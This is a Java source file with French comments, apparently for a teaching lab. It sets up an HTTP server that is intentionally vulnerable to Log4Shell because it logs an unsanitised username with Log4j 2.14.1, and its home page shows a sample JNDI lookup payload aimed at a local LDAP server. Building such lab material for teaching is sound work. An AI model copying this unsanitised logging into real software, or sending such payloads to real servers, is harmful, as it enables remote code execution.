package com.althea.lab;

import org.apache.logging.log4j.LogManager;
import org.apache.logging.log4j.Logger;
import com.sun.net.httpserver.HttpServer;
import com.sun.net.httpserver.HttpHandler;
import com.sun.net.httpserver.HttpExchange;

import java.io.*;
import java.net.InetSocketAddress;
import java.net.URLDecoder;
import java.nio.charset.StandardCharsets;

/**
 * Application vulnérable à Log4Shell (CVE-2021-44228)
 * 
 * ATTENTION : Ce code est intentionnellement vulnérable à des fins pédagogiques.
 * Ne jamais déployer en production.
 * 
 * La vulnérabilité : Log4j 2.x avant 2.15.0 interprète les JNDI lookups
 * dans les messages loggés, permettant une exécution de code distant (RCE).
 */
public class VulnerableApp {

    // Log4j 2.14.1 — version vulnérable
    private static final Logger logger = LogManager.getLogger(VulnerableApp.class);

    public static void main(String[] args) throws Exception {
        System.out.println("=================================================");
        System.out.println("  App vulnérable Log4Shell — CVE-2021-44228");
        System.out.println("  Log4j version : 2.14.1 (VULNERABLE)");
        System.out.println("  Serveur démarré sur http://localhost:8080");
        System.out.println("=================================================\n");

        HttpServer server = HttpServer.create(new InetSocketAddress(8080), 0);
        server.createContext("/login", new LoginHandler());
        server.createContext("/", new HomeHandler());
        server.start();

        System.out.println("[INFO] Serveur HTTP démarré sur le port 8080");
        System.out.println("[INFO] Endpoint vulnérable : POST /login?username=<payload>");
    }

    // Handler de la page d'accueil
    static class HomeHandler implements HttpHandler {
        @Override
        public void handle(HttpExchange exchange) throws IOException {
            String response = "<html><body>"
                + "<h1>App vulnérable Log4Shell</h1>"
                + "<p>Endpoint : <code>GET /login?username=VOTRE_PAYLOAD</code></p>"
                + "<p>Exemple normal : <a href='/login?username=alice'>/login?username=alice</a></p>"
                + "<p>Exemple exploit : <code>/login?username=${jndi:ldap://127.0.0.1:1389/exploit}</code></p>"
                + "</body></html>";
            exchange.sendResponseHeaders(200, response.getBytes().length);
            OutputStream os = exchange.getResponseBody();
            os.write(response.getBytes());
            os.close();
        }
    }

    // Handler vulnérable : logue directement le paramètre utilisateur sans sanitisation
    static class LoginHandler implements HttpHandler {
        @Override
        public void handle(HttpExchange exchange) throws IOException {
            String query = exchange.getRequestURI().getQuery();
            String username = "anonymous";

            if (query != null && query.startsWith("username=")) {
                username = URLDecoder.decode(query.substring(9), StandardCharsets.UTF_8);
            }

            // ⚠️ VULNÉRABILITÉ : Log4j 2.14.1 va interpréter ${jndi:ldap://...}
            // si le username contient ce pattern, une connexion JNDI sera ouverte
            logger.info("Tentative de connexion de l'utilisateur : {}", username);

            String response;
            if (username.startsWith("${")) {
                response = "Username reçu et loggé (payload JNDI détecté dans les logs !)";
            } else {
                response = "Bonjour " + username + " ! (username loggé par Log4j)";
            }

            exchange.sendResponseHeaders(200, response.getBytes().length);
            OutputStream os = exchange.getResponseBody();
            os.write(response.getBytes());
            os.close();
        }
    }
}
